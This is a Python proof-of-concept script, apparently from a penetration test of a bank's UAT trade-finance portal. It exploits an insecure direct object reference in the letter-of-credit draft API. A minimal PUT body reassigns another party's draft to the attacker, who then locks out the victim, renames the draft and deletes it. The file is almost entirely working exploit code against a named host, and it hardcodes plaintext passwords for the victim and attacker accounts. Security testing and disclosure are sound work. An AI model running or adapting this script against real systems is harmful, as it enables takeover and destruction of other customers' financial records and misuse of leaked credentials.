#!/usr/bin/env python3
"""
PTM-15 / OBDX Trade Finance (tx-protrade-uat2.adcb.com)
F-02 (TC-SEC-02 related) - Import LC Draft Ownership Takeover via IDOR
Bypass of the full-DTO ownership check using a minimal-body PUT.

Affected endpoint:
  PUT /digx-tradefinance/tradefinance/v1/letterofcredits/{letterOfCreditId}?locale=en

Attack chain (all via the real UAT APIs):
  1. Victim (AMPSREJAN, CID 260639 / G11484678) creates a private Import LC draft.
  2. Attacker (PSMAKER2, CID 254768 / G254768 - a different corporate party)
     tries to read the draft (VICTIM: GET draft -> 400 DIGX_LC_060 / DIGX_LC_062).
  3. Attacker sends a full-DTO PUT directly -> blocked by the new check
     (400 DIGX_LC_061 / DIGX_LC_066 "You do not have access to update the draft").
  4. Attacker sends a minimal-body PUT with only the draft id and their own
     partyId token:
        {"id": <draftId>, "partyId": {"displayValue":"254768","value":"<token>","masked":false}}
     -> 200 SUCCESSFUL; ownership is reassigned to PSMAKER2.
  5. Attacker now reads the draft (200; userId = PSMAKER2, party = 254768), and a
     full-DTO PUT now succeeds because the attacker is the owner (draft renamed).
  6. Victim's GET is denied (400 DIGX_LC_060 / DIGX_LC_062).
  7. Attacker DELETE -> 200; victim GET returns a blank 493-byte draft template.

Dependencies:
  python3 + requests  (pip install requests)

Usage:
  python3 poc_idor_takeover.py
  python3 poc_idor_takeover.py --proxy http://127.0.0.1:8080
  python3 poc_idor_takeover.py --draft-id 12428          # use an existing victim draft (kept by default)
  python3 poc_idor_takeover.py --draft-id 12428 --delete # delete the supplied draft as the attacker
  python3 poc_idor_takeover.py --keep                    # stop before the DELETE step
"""

import argparse
import base64
import datetime
import json
import os
import random
import re
import sys
import urllib.parse

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    print("[-] requests is required: pip install requests")
    sys.exit(1)

BASE = "https://tx-protrade-uat2.adcb.com"
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36")
TEMPLATE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "lc_template.json")

VICTIM_USER = "AMPSREJAN"
VICTIM_PASS = "Adcb@100"
ATTACKER_USER = "PSMAKER2"
ATTACKER_PASS = "Test@100"


# ----------------------------------------------------------------------------
# Login (replicates OBDX RSA login + session priming)
# ----------------------------------------------------------------------------
def rsa_encrypt_pkcs1v15(message: bytes, modulus_hex: str, exponent_hex: str) -> str:
    """RSA PKCS#1 v1.5 type-2 encryption using only Python ints. Returns base64."""
    n = int(modulus_hex, 16)
    e = int(exponent_hex or "010001", 16)
    k = (n.bit_length() + 7) // 8
    ps_len = k - len(message) - 3
    if ps_len < 8:
        raise ValueError("RSA key too small for message")
    ps = bytearray()
    while len(ps) < ps_len:
        ps.extend(b for b in os.urandom(ps_len - len(ps)) if b != 0)
    ps = bytes(ps[:ps_len])
    em = b"\x00\x02" + ps + b"\x00" + message
    c = pow(int.from_bytes(em, "big"), e, n)
    return base64.b64encode(c.to_bytes(k, "big")).decode()


def make_session(proxy=None):
    s = requests.Session()
    s.verify = True
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    s.headers.update({
        "User-Agent": UA,
        "Accept": "application/json, text/javascript, */*; q=0.01",
        "Accept-Language": "en-US,en;q=0.9",
        "X-Requested-With": "XMLHttpRequest",
    })
    return s


def login(user, password, proxy=None):
    s = make_session(proxy)
    s.get(BASE + "/", timeout=30)
    lh = {
        "X-Current-Page": "login-form-main",
        "X-Target-Unit": "OBDX_BU",
        "Referer": BASE + "/?ojr=login-form-main%3Bmodule%3Dlogin",
        "Origin": BASE,
    }
    pk = s.get(BASE + "/digx-infra/login/v1/publicKey?locale=en", headers=lh, timeout=30).json()
    dto = pk["publicKeyDTO"]
    salt = s.post(BASE + "/digx-infra/login/v1/salt?locale=en",
                  headers={**lh, "Content-Type": "application/json"}, data="", timeout=30).json()
    salt_id = urllib.parse.unquote(salt["saltDTO"]["id"])
    enc_b64 = rsa_encrypt_pkcs1v15((password + " " + salt_id).encode(), dto["modulus"],
                                   dto.get("publicExponent", "010001"))
    payload = {"userName": user, "password": urllib.parse.quote(enc_b64, safe="")}
    r = s.post(BASE + "/digx-infra/login/cz/v1/login?locale=en",
               headers={**lh, "Content-Type": "application/json",
                        "X-Authentication-Type": "CRED"},
               data=json.dumps(payload), timeout=30)
    try:
        token = r.json().get("token")
    except Exception:
        token = None
    if not token:
        raise RuntimeError(f"login {user} failed HTTP {r.status_code}: {r.text[:300]}")
    s.headers.update({
        "Authorization": "Bearer " + token,
        "X-Token-Type": "JWT",
        "X-Target-Unit": "OBDX_BU",
        "X-Current-Page": "home",
        "Origin": BASE,
    })
    me = s.get(BASE + "/digx-common/user/v1/me?locale=en", timeout=30)
    if me.status_code != 200:
        raise RuntimeError(f"/me failed HTTP {me.status_code}: {me.text[:300]}")
    return s, me.json()


# ----------------------------------------------------------------------------
# Helpers
# ----------------------------------------------------------------------------
def compact(text, n=520):
    return " ".join((text or "").split())[:n]


def set_dict(payload, suffix, value):
    for dd in payload.get("dictionaryArray") or []:
        for kv in dd.get("nameValuePairDTOArray") or []:
            nm = (kv.get("genericName") or kv.get("name") or "").split(".")[-1]
            if nm == suffix:
                kv["value"] = value


def resp_info(r):
    """Extract human-friendly status/code/validation info from an OBDX response."""
    out = {"http": r.status_code, "raw": compact(r.text, 520)}
    try:
        j = r.json()
    except Exception:
        return out
    m = j.get("message") or {}
    st = j.get("status") or {}
    out["result"] = st.get("result") or j.get("result") or ""
    out["code"] = m.get("code") or j.get("code") or ""
    out["title"] = m.get("title") or j.get("title") or ""
    out["detail"] = (m.get("detail") or "")[:180]
    vers = m.get("validationError") or j.get("validationError") or []
    out["validation"] = [f"{v.get('errorCode')}: {v.get('errorMessage')}" for v in vers
                         if isinstance(v, dict)]
    # common draft fields
    lc = j.get("letterOfCredit") or {}
    if lc:
        out["draft"] = {
            "id": lc.get("id"),
            "name": lc.get("name"),
            "state": lc.get("state"),
            "userId": lc.get("userId"),
            "partyId": (lc.get("partyId") or {}).get("displayValue"),
            "partyToken": (lc.get("partyId") or {}).get("value"),
            "len": len(r.text),
        }
    return out


def show_resp(label, r, n=520):
    info = resp_info(r)
    print(f"    HTTP {info['http']}")
    if info.get("code") or info.get("title") or info.get("validation"):
        print(f"    code={info.get('code')} title={info.get('title')}")
        if info.get("detail"):
            print(f"    detail={info.get('detail')}")
        for v in info.get("validation") or []:
            print(f"    validationError: {v}")
    if info.get("draft"):
        d = info["draft"]
        print(f"    draft: id={d['id']} name={d['name']!r} state={d['state']} "
              f"userId={d['userId']} partyId={d['partyId']} len={d['len']}")
    if not info.get("code") and not info.get("draft"):
        print(f"    body: {compact(r.text, n)}")
    return info


def demand_deposit_account(session, party_display):
    """Get an active AED account owned by the given party/CID from the DDA API."""
    r = session.get(BASE + "/digx-common/dda/v1/demandDeposit?locale=en", timeout=30)
    if r.status_code != 200:
        raise RuntimeError(f"demandDeposit failed HTTP {r.status_code}: {r.text[:200]}")
    accts = (r.json().get("accounts") or [])
    for a in accts:
        if (a.get("status") == "ACTIVE" and a.get("currencyCode") == "AED"
                and (a.get("partyId") or {}).get("displayValue") == party_display):
            return a
    for a in accts:
        if a.get("status") == "ACTIVE" and a.get("currencyCode") == "AED":
            return a
    raise RuntimeError("No active AED account found for " + str(party_display))


def party_relationships(me):
    return ((me.get("userProfile") or {}).get("userPartyRelationshipDTOs") or [])


# ----------------------------------------------------------------------------
# Victim draft creation
# ----------------------------------------------------------------------------
def create_victim_draft(victim_s, victim_me, tag):
    up = victim_me["userProfile"]
    party = up["partyId"]
    party_token = party["value"]
    party_display = party["displayValue"]
    rels = party_relationships(victim_me)
    rel = next((r for r in rels if r["partyId"]["value"] == party_token), None)
    acct = demand_deposit_account(victim_s, party_display)

    with open(TEMPLATE) as f:
        p = json.load(f)

    stamp = tag or (str(int(datetime.datetime.now(datetime.timezone.utc).timestamp()))[-6:] + str(random.randint(10, 99)))
    p["partyId"] = party
    p["partyName"] = (rel or {}).get("partyName", p.get("partyName"))
    p["branchId"] = "299"
    p["state"] = "DRAFT"
    p["autoSaved"] = True
    p["currentUser"] = True
    p.pop("id", None)
    p.pop("beneId", None)
    p["name"] = "POC_IDOR_VICTIM_" + stamp
    p["counterPartyName"] = "POC_BENE_" + stamp
    p["counterPartyId"] = {"displayValue": None, "value": None, "masked": False}

    acct_obj = {"displayValue": acct["id"]["displayValue"],
                "value": acct["id"]["value"], "masked": False}
    p["chargeAccount1"] = dict(acct_obj)
    p["principalAccount1"] = dict(acct_obj)
    p["marginAccount1"] = dict(acct_obj)
    for k in ("ChargesAccount", "PrincipalAccount", "MarginAccount"):
        set_dict(p, k, acct["id"]["value"])
    for k in ("ChargesAccountDisplayValue", "PrincipalAccountDisplayValue",
              "MarginAccountDetails"):
        set_dict(p, k, acct["id"]["displayValue"])
    set_dict(p, "CustomerReferenceNumber", party_display + "IMLCPOC" + stamp)
    set_dict(p, "PrincipalAccountBranch", acct.get("branchCode") or "101")
    set_dict(p, "MarginAccountBranch", acct.get("branchCode") or "101")
    set_dict(p, "DebitBranch", acct.get("branchCode") or "101")
    set_dict(p, "PrincipalAccountCurrency", "AED")
    set_dict(p, "MarginAccountCurrency", "AED")
    set_dict(p, "DebitCurrency", "AED")

    today = datetime.datetime.now(datetime.timezone.utc).date()
    p["applicationDate"] = today.isoformat() + "T00:00:00"
    p["expiryDate"] = (today + datetime.timedelta(days=180)).isoformat() + "T00:00:00"
    if p.get("shipmentDetails") is not None:
        p["shipmentDetails"]["date"] = (today + datetime.timedelta(days=165)).isoformat() + "T00:00:00"
    p["attachedDocuments"] = []
    p["deletedDocuments"] = []
    return p


# ----------------------------------------------------------------------------
# Attacker full-DTO builder
# ----------------------------------------------------------------------------
def build_attacker_full_dto(att_s, att_me, draft_id, tag):
    """Build a complete attacker-owned Import LC draft DTO (same shape as UI save-draft)."""
    up = att_me["userProfile"]
    party = up["partyId"]
    party_token = party["value"]
    party_display = party["displayValue"]
    rels = party_relationships(att_me)
    rel = next((r for r in rels if r["partyId"]["value"] == party_token), None)
    acct = demand_deposit_account(att_s, party_display)

    with open(TEMPLATE) as f:
        p = json.load(f)

    p["partyId"] = party
    p["partyName"] = (rel or {}).get("partyName", p.get("partyName"))
    p["branchId"] = "299"
    p["state"] = "DRAFT"
    p["autoSaved"] = True
    p["currentUser"] = True
    p.pop("beneId", None)
    p["id"] = int(draft_id)
    p["name"] = "STOLEN_BY_" + tag + "_" + str(draft_id)

    acct_obj = {"displayValue": acct["id"]["displayValue"],
                "value": acct["id"]["value"], "masked": False}
    p["chargeAccount1"] = dict(acct_obj)
    p["principalAccount1"] = dict(acct_obj)
    p["marginAccount1"] = dict(acct_obj)
    for k in ("ChargesAccount", "PrincipalAccount", "MarginAccount"):
        set_dict(p, k, acct["id"]["value"])
    for k in ("ChargesAccountDisplayValue", "PrincipalAccountDisplayValue",
              "MarginAccountDetails"):
        set_dict(p, k, acct["id"]["displayValue"])
    set_dict(p, "CustomerReferenceNumber", party_display + "IMLCSTOLEN" + str(draft_id))
    set_dict(p, "PrincipalAccountBranch", acct.get("branchCode") or "101")
    set_dict(p, "MarginAccountBranch", acct.get("branchCode") or "101")
    set_dict(p, "DebitBranch", acct.get("branchCode") or "101")
    set_dict(p, "PrincipalAccountCurrency", "AED")
    set_dict(p, "MarginAccountCurrency", "AED")
    set_dict(p, "DebitCurrency", "AED")

    today = datetime.datetime.now(datetime.timezone.utc).date()
    p["applicationDate"] = today.isoformat() + "T00:00:00"
    p["expiryDate"] = (today + datetime.timedelta(days=180)).isoformat() + "T00:00:00"
    if p.get("shipmentDetails") is not None:
        p["shipmentDetails"]["date"] = (today + datetime.timedelta(days=165)).isoformat() + "T00:00:00"
    p["attachedDocuments"] = []
    p["deletedDocuments"] = []
    return p


def get_draft(s, draft_id, label="GET"):
    r = s.get(BASE + f"/digx-tradefinance/tradefinance/v1/letterofcredits/drafts/{draft_id}?locale=en",
              timeout=30)
    print(f"    [{label}] HTTP {r.status_code}")
    return r


# ----------------------------------------------------------------------------
# Main
# ----------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser(description="PTM-15 F-02 IDOR PoC (minimal-PUT bypass)")
    ap.add_argument("--victim-user", default=VICTIM_USER)
    ap.add_argument("--victim-pass", default=VICTIM_PASS)
    ap.add_argument("--attacker-user", default=ATTACKER_USER)
    ap.add_argument("--attacker-pass", default=ATTACKER_PASS)
    ap.add_argument("--draft-id", default=None, help="existing victim-owned draft id (skips creation)")
    ap.add_argument("--delete", action="store_true", help="delete a draft supplied via --draft-id after the test")
    ap.add_argument("--keep", action="store_true", help="stop before the final DELETE (do not delete)")
    ap.add_argument("--proxy", default=None, help="optional proxy, e.g. http://127.0.0.1:8080")
    args = ap.parse_args()

    print("=" * 78)
    print(" PTM-15 | F-02 IDOR PoC - Import LC draft ownership takeover (minimal PUT)")
    print(" Target: " + BASE)
    print("=" * 78)

    # --- Step 0: logins -----------------------------------------------------
    print("\n[STEP 0] Authenticate victim and attacker accounts")
    print(f"  Victim   : {args.victim_user}")
    print(f"  Attacker : {args.attacker_user}")
    try:
        victim_s, victim_me = login(args.victim_user, args.victim_pass, args.proxy)
        attacker_s, attacker_me = login(args.attacker_user, args.attacker_pass, args.proxy)
    except Exception as e:
        print("[-] Login failed:", e)
        return 1

    vup = victim_me["userProfile"]
    aup = attacker_me["userProfile"]
    v_rels = [r["partyId"]["displayValue"] for r in party_relationships(victim_me)]
    a_rels = [r["partyId"]["displayValue"] for r in party_relationships(attacker_me)]
    print(f"  Victim   : userId={vup['userId']} user={vup['userName']} "
          f"party={vup['partyId']['displayValue']} group={vup.get('groupCorporateId')} roles={vup.get('roles')}")
    print(f"             linked CIDs: {', '.join(v_rels)}")
    print(f"  Attacker : userId={aup['userId']} user={aup['userName']} "
          f"party={aup['partyId']['displayValue']} group={aup.get('groupCorporateId')} roles={aup.get('roles')}")
    print(f"             linked CIDs: {', '.join(a_rels)}")
    if vup["partyId"]["displayValue"] not in a_rels and aup["partyId"]["displayValue"] not in v_rels:
        print("  [+] Attacker is NOT linked to the victim's primary CID -> cross-party/cross-tenant test")
    else:
        print("  [!] Accounts share a primary CID; adjust accounts for a true cross-party test")

    # --- Step 0b: ensure target draft --------------------------------------
    created = False
    if args.draft_id:
        draft_id = str(args.draft_id)
        print(f"\n  Using supplied draft id: {draft_id}")
        own = get_draft(victim_s, draft_id, "victim precondition")
        oi = resp_info(own)
        if own.status_code != 200:
            print("[-] Victim cannot read the supplied draft:", compact(own.text, 300))
            return 2
        print(f"    owner userId={oi['draft']['userId']} party={oi['draft']['partyId']} "
              f"name={oi['draft']['name']!r} state={oi['draft']['state']}")
    else:
        print("\n[STEP 0b] Victim creates a fresh Import LC draft")
        tag = str(int(datetime.datetime.now(datetime.timezone.utc).timestamp()))[-6:] + str(random.randint(10, 99))
        payload = create_victim_draft(victim_s, victim_me, tag)
        r = victim_s.post(BASE + "/digx-tradefinance/tradefinance/v1/letterofcredits?locale=en",
                          headers={"Content-Type": "application/json",
                                   "X-Current-Page": "initiate-letter-of-credit"},
                          data=json.dumps(payload), timeout=60)
        print(f"  POST /digx-tradefinance/tradefinance/v1/letterofcredits?locale=en -> HTTP {r.status_code}")
        try:
            j = r.json()
            draft_id = str(j["letterOfCredit"]["id"])
        except Exception:
            print("[-] Draft creation failed:", compact(r.text, 500))
            return 2
        created = True
        print(f"  [+] Victim draft created: id={draft_id} name={payload['name']!r}")
        own = get_draft(victim_s, draft_id)
        oi = resp_info(own)
        print(f"    victim GET: userId={oi['draft']['userId']} party={oi['draft']['partyId']} "
              f"name={oi['draft']['name']!r} state={oi['draft']['state']}")

    victim_party = oi["draft"]["partyId"]
    victim_user_id = oi["draft"]["userId"]

    # --- Step 1: attacker read is denied ----------------------------------
    print("\n[STEP 1] Attacker tries to read the victim's draft (precondition)")
    r = get_draft(attacker_s, draft_id)
    info = show_resp("attacker GET", r)
    if r.status_code == 400:
        codes = info.get("validation") or []
        print("    [+] Access denied as expected (DIGX_LC_060 / DIGX_LC_062)")
    else:
        print("    [!] Unexpected response for foreign draft GET")

    # --- Step 2: direct full-DTO PUT is blocked (the deployed fix) --------
    print("\n[STEP 2] Attacker sends a full-DTO PUT directly (current patch check)")
    full_dto = build_attacker_full_dto(attacker_s, attacker_me, draft_id, args.attacker_user.upper())
    r = attacker_s.put(BASE + f"/digx-tradefinance/tradefinance/v1/letterofcredits/{draft_id}?locale=en",
                       headers={"Content-Type": "application/json",
                                "X-Current-Page": "initiate-letter-of-credit"},
                       data=json.dumps(full_dto), timeout=60)
    info = show_resp("attacker full-DTO PUT", r)
    if r.status_code == 400:
        print("    [+] Direct full-DTO update is blocked by the server ownership check")
        print("        (DIGX_LC_061 / DIGX_LC_066: You do not have access to update the draft)")

    # --- Step 3: minimal-body PUT reassigns ownership ---------------------
    print("\n[STEP 3] Attacker sends the minimal-body PUT (ownership bypass)")
    minimal = {
        "id": int(draft_id),
        "partyId": {
            "displayValue": aup["partyId"]["displayValue"],
            "value": aup["partyId"]["value"],
            "masked": False,
        },
    }
    print("    PUT /digx-tradefinance/tradefinance/v1/letterofcredits/" + draft_id + "?locale=en")
    print("    body: " + json.dumps(minimal))
    r = attacker_s.put(BASE + f"/digx-tradefinance/tradefinance/v1/letterofcredits/{draft_id}?locale=en",
                       headers={"Content-Type": "application/json",
                                "X-Current-Page": "initiate-letter-of-credit"},
                       data=json.dumps(minimal), timeout=60)
    info = show_resp("attacker minimal PUT", r)
    if r.status_code != 200:
        print("[-] Minimal PUT did not return 200; cannot continue")
        return 3
    print("    [+] Minimal PUT accepted (200 SUCCESSFUL)")

    # --- Step 4: attacker now reads the draft -----------------------------
    print("\n[STEP 4] Attacker reads the draft after minimal PUT")
    r = get_draft(attacker_s, draft_id)
    info = show_resp("attacker GET", r)
    if info.get("draft"):
        print("    [+] Draft now owned by attacker: userId=" + str(info["draft"]["userId"]) +
              " party=" + str(info["draft"]["partyId"]))
    # owner perspective
    r_owner = get_draft(victim_s, draft_id, "victim GET after minimal PUT")
    oi2 = show_resp("victim GET after minimal PUT", r_owner, 300)

    # --- Step 5: attacker full-DTO PUT now succeeds -----------------------
    print("\n[STEP 5] Attacker sends full-DTO PUT now that they are the owner")
    full_dto["name"] = "STOLEN_BY_" + args.attacker_user.upper() + "_" + draft_id
    r = attacker_s.put(BASE + f"/digx-tradefinance/tradefinance/v1/letterofcredits/{draft_id}?locale=en",
                       headers={"Content-Type": "application/json",
                                "X-Current-Page": "initiate-letter-of-credit"},
                       data=json.dumps(full_dto), timeout=60)
    info = show_resp("attacker full-DTO PUT #2", r)

    # --- Step 6: verify takeover + owner lockout --------------------------
    print("\n[STEP 6] Verify takeover and original owner lockout")
    r = get_draft(attacker_s, draft_id)
    info = show_resp("attacker GET final", r)
    if info.get("draft"):
        print(f"    attacker sees: name={info['draft']['name']!r} userId={info['draft']['userId']} "
              f"party={info['draft']['partyId']} state={info['draft']['state']}")
    r = get_draft(victim_s, draft_id, "victim GET after full takeover")
    info_owner = show_resp("victim GET after full takeover", r, 300)
    if r.status_code == 400:
        print("    [+] Victim is locked out (400 DIGX_LC_060 / DIGX_LC_062)")

    # --- Step 7: attacker deletes the draft -------------------------------
    should_delete = (not args.keep) and (created or args.delete)
    if should_delete:
        print("\n[STEP 7] Attacker deletes the taken-over draft")
        r = attacker_s.delete(BASE + f"/digx-tradefinance/tradefinance/v1/letterofcredits/{draft_id}?locale=en",
                              headers={"X-Current-Page": "initiate-letter-of-credit"}, timeout=30)
        info = show_resp("attacker DELETE", r)
        r = get_draft(victim_s, draft_id, "victim GET after delete")
        print(f"    victim GET after DELETE -> HTTP {r.status_code}, {len(r.text)} bytes (blank template = 493)")
    else:
        print("\n[STEP 7] DELETE skipped (--keep or supplied draft without --delete)")

    print("\n" + "=" * 78)
    print(" RESULT: The full-DTO direct update is blocked, but the minimal-body PUT")
    print(" still reassigns ownership of another user's (another CID's) draft.")
    print(" Cross-party/cross-CID IDOR - VULNERABLE (F-02 remains open).")
    print("=" * 78)
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as e:
        print("[-] PoC error:", e)
        sys.exit(1)
